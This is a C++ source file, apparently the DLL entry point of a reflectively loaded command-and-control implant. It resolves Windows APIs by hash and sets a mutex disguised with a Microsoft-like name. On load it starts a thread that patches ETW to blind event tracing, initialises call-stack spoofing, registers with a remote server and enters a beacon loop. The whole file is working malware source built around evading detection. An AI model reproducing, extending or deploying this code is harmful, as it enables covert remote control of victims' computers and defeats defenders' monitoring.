#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include "ReflectiveLoader.h"
#include "core/agent.h"
#include "core/AgentConfig.h"
#include "core/GetTargetInfo.h"
#include "api_resolver/resolver.h"
#include "evasion/patching/etw_patching.h"
#include "evasion/anti-sandbox/antisandbox.h"
#include "evasion/spoof/spoof_beacon.h"

extern "C" HINSTANCE hAppInstance;

#define ERROR_ALREADY_EXISTS_ 183

static HANDLE g_mutex = nullptr;

static bool AlreadyRunning() {
    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return false;

    typedef HANDLE (WINAPI* pCreateMutexW)(LPSECURITY_ATTRIBUTES, BOOL, LPCWSTR);
    typedef DWORD  (WINAPI* pGetLastError)();

    pCreateMutexW MyCreateMutexW = (pCreateMutexW)GetExportByHash(k32, H_CREATEMUTEXW);
    pGetLastError MyGetLastError = (pGetLastError)GetExportByHash(k32, H_GETLASTERROR);
    if (!MyCreateMutexW || !MyGetLastError) return false;

    g_mutex = MyCreateMutexW(nullptr, FALSE, L"Local\\Microsoft\\InputHost_Mtx");
    if (!g_mutex) return false;

    return MyGetLastError() == ERROR_ALREADY_EXISTS_;
}

static void ReleaseInstanceMutex() {
    if (g_mutex) {
        CloseHandle(g_mutex);
        g_mutex = nullptr;
    }
}

static DWORD WINAPI BeaconThread(LPVOID lpParameter) {
    (void)lpParameter;

    etwpatching();
    SpoofInit();

    AgentConfig cfg = GetAgentConfig();
    TargetInfo  info = {};

    bool registered = false;
    for (int i = 0; i < 5; i++) {
        MyString id = RegisterAgent(info, cfg);
        if (!id.empty()) {
            registered = true;
            break;
        }
        Sleep(2000);
    }

    if (!registered) {
        ReleaseInstanceMutex();
        return 1;
    }

    BeaconLoop(cfg);
    ReleaseInstanceMutex();
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD dwReason, LPVOID lpReserved) {
    BOOL bReturnValue = TRUE;
    switch (dwReason) {
        case DLL_QUERY_HMODULE:
            if (lpReserved != NULL)
                *(HMODULE *)lpReserved = hAppInstance;
            break;

        case DLL_PROCESS_ATTACH: {
            hAppInstance = hinstDLL;

            if (AlreadyRunning())
                break;

            HANDLE hThread = CreateThread(NULL, 0, BeaconThread, NULL, 0, NULL);
            if (hThread)
                CloseHandle(hThread);
            break;
        }

        case DLL_PROCESS_DETACH:
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
            break;
    }
    return bReturnValue;
}
